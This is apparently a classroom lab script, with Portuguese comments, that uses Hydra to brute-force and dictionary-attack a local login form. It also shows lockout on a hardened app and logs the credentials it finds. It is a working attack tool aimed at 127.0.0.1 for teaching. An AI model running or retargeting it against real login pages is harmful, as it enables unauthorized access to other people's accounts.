#!/usr/bin/env bash
# ============================================================
#  ataque_hydra.sh — Simulação de Brute Force com Hydra
#  Atividade: Segurança de Credenciais e Autenticação — IFTM
#
#  ATENÇÃO: Execute APENAS em ambiente de laboratório isolado.
#  Uso contra sistemas não autorizados é crime (Lei 12.737/2012).
# ============================================================

set -e

# ── Configurações do alvo ────────────────────────────────────
HOST="127.0.0.1"
PORTA="5000"
USUARIO="admin"                             # Usuário-alvo
WORDLIST="wordlists/wordlist.txt"           # Lista de senhas
URL_ALVO="http://${HOST}:${PORTA}/login"

# ── Parâmetros do formulário HTML ───────────────────────────
# Obtenha estes valores inspecionando o formulário HTML:
#   - F_USUARIO: name do campo de usuário
#   - F_SENHA:   name do campo de senha
#   - F_FALHA:   texto exibido quando o login FALHA
F_USUARIO="usuario"
F_SENHA="senha"
F_FALHA="Usuário ou senha inválidos"

VERMELHO='\033[0;31m'
VERDE='\033[0;32m'
AMARELO='\033[1;33m'
AZUL='\033[0;34m'
RESET='\033[0m'

banner() {
  echo -e "${VERMELHO}"
  echo "  ██╗  ██╗██╗   ██╗██████╗ ██████╗  █████╗ "
  echo "  ██║  ██║╚██╗ ██╔╝██╔══██╗██╔══██╗██╔══██╗"
  echo "  ███████║ ╚████╔╝ ██║  ██║██████╔╝███████║"
  echo "  ██╔══██║  ╚██╔╝  ██║  ██║██╔══██╗██╔══██║"
  echo "  ██║  ██║   ██║   ██████╔╝██║  ██║██║  ██║"
  echo "  ╚═╝  ╚═╝   ╚═╝   ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝"
  echo -e "${RESET}"
  echo -e "${AMARELO}  Simulação Educacional — LAB IFTM${RESET}"
  echo ""
}

verificar_dependencias() {
  echo -e "${AZUL}[*] Verificando dependências...${RESET}"
  for cmd in hydra curl; do
    if command -v "$cmd" &>/dev/null; then
      echo -e "${VERDE}  ✓ ${cmd} encontrado${RESET}"
    else
      echo -e "${VERMELHO}  ✗ ${cmd} não encontrado. Instale com: sudo apt install ${cmd}${RESET}"
      exit 1
    fi
  done
}

verificar_alvo() {
  echo -e "\n${AZUL}[*] Verificando disponibilidade do alvo...${RESET}"
  if curl -sf "$URL_ALVO" -o /dev/null; then
    echo -e "${VERDE}  ✓ Alvo acessível em ${URL_ALVO}${RESET}"
  else
    echo -e "${VERMELHO}  ✗ Alvo inacessível. Verifique se app_vulneravel.py está rodando.${RESET}"
    exit 1
  fi
}

fase1_ataque_simples() {
  echo -e "\n${AMARELO}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
  echo -e "${AMARELO}  FASE 1A: Ataque contra senha FRACA (admin / admin123)${RESET}"
  echo -e "${AMARELO}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
  echo ""

  MINI_WORDLIST="wordlists/mini_wordlist.txt"
  INICIO=$(date +%s)

  hydra \
    -l  "$USUARIO" \
    -P  "$MINI_WORDLIST" \
    -s  "$PORTA" \
    -V  \
    -f  \
    -t  4 \
    "${HOST}" \
    http-post-form \
    "/login:${F_USUARIO}=^USER^&${F_SENHA}=^PASS^:${F_FALHA}" \
    2>&1 | tee logs_hydra_fase1a.txt

  FIM=$(date +%s)
  echo -e "\n${VERDE}[+] Fase 1A concluída em $((FIM - INICIO))s${RESET}"
  echo -e "${VERDE}[+] Log salvo em: logs_hydra_fase1a.txt${RESET}"
}

fase1_ataque_wordlist() {
  echo -e "\n${AMARELO}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
  echo -e "${AMARELO}  FASE 1B: Dictionary Attack com wordlist completa${RESET}"
  echo -e "${AMARELO}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
  echo ""
  echo -e "${AZUL}[*] Alvos: admin, joao, maria, pedro${RESET}"
  echo -e "${AZUL}[*] Wordlist: ${WORDLIST}${RESET}"
  echo -e "${AZUL}[*] Threads: 8 | Parar ao encontrar 1ª credencial (-f)${RESET}"
  echo ""

  INICIO=$(date +%s)

  hydra \
    -L  wordlists/usuarios.txt \
    -P  "$WORDLIST" \
    -s  "$PORTA" \
    -V  \
    -f  \
    -t  8 \
    -o  logs_hydra_fase1b.txt \
    "${HOST}" \
    http-post-form \
    "/login:${F_USUARIO}=^USER^&${F_SENHA}=^PASS^:${F_FALHA}"

  FIM=$(date +%s)
  DURACAO=$((FIM - INICIO))
  echo -e "\n${VERDE}[+] Fase 1B concluída em ${DURACAO}s${RESET}"
  echo -e "${VERDE}[+] Resultados salvos em: logs_hydra_fase1b.txt${RESET}"
}

fase2_ataque_app_segura() {
  echo -e "\n${AMARELO}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
  echo -e "${AMARELO}  FASE 2: Tentativa de ataque contra APP SEGURA (porta 5001)${RESET}"
  echo -e "${AMARELO}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
  echo ""
  echo -e "${AZUL}[*] Esperado: IP bloqueado após ${MAX_TENT:-3} tentativas${RESET}"
  echo ""

  hydra \
    -l  "admin" \
    -P  "$WORDLIST" \
    -s  5001 \
    -V  \
    -t  1 \
    "${HOST}" \
    http-post-form \
    "/login:${F_USUARIO}=^USER^&${F_SENHA}=^PASS^:${F_FALHA}" \
    2>&1 | head -30 | tee logs_hydra_fase2.txt

  echo -e "\n${VERDE}[+] Observe no log da app_segura.py o bloqueio de IP.${RESET}"
  echo -e "${VERDE}[+] Verifique: curl http://${HOST}:5001/status/bloqueios${RESET}"
}

gerar_relatorio() {
  echo -e "\n${AZUL}[*] Gerando relatório consolidado...${RESET}"
  RELATORIO="relatorio_ataque_$(date +%Y%m%d_%H%M%S).txt"

  {
    echo "=== RELATÓRIO DE ATAQUE — LAB IFTM ==="
    echo "Data: $(date '+%d/%m/%Y %H:%M:%S')"
    echo "Alvo: ${URL_ALVO}"
    echo ""
    echo "--- Resultados Fase 1A ---"
    grep -i "found\|valid password\|host:" logs_hydra_fase1a.txt 2>/dev/null || echo "(sem resultados)"
    echo ""
    echo "--- Resultados Fase 1B ---"
    cat logs_hydra_fase1b.txt 2>/dev/null || echo "(sem resultados)"
    echo ""
    echo "--- Status Fase 2 (app segura) ---"
    head -10 logs_hydra_fase2.txt 2>/dev/null || echo "(não executado)"
  } > "$RELATORIO"

  echo -e "${VERDE}[+] Relatório salvo em: ${RELATORIO}${RESET}"
}

# ── Menu principal ──────────────────────────────────────────
banner
verificar_dependencias
verificar_alvo

echo ""
echo -e "${AZUL}Selecione a fase do ataque:${RESET}"
echo "  1) Fase 1A — Ataque simples (senha fraca, mini wordlist)"
echo "  2) Fase 1B — Dictionary Attack (wordlist completa)"
echo "  3) Fase 2  — Ataque contra app SEGURA (demonstração do bloqueio)"
echo "  4) Executar tudo em sequência"
echo ""
read -rp "Escolha [1-4]: " OPCAO

case "$OPCAO" in
  1) fase1_ataque_simples ;;
  2) fase1_ataque_wordlist ;;
  3) fase2_ataque_app_segura ;;
  4)
    fase1_ataque_simples
    fase1_ataque_wordlist
    fase2_ataque_app_segura
    gerar_relatorio
    ;;
  *) echo -e "${VERMELHO}Opção inválida.${RESET}"; exit 1 ;;
esac
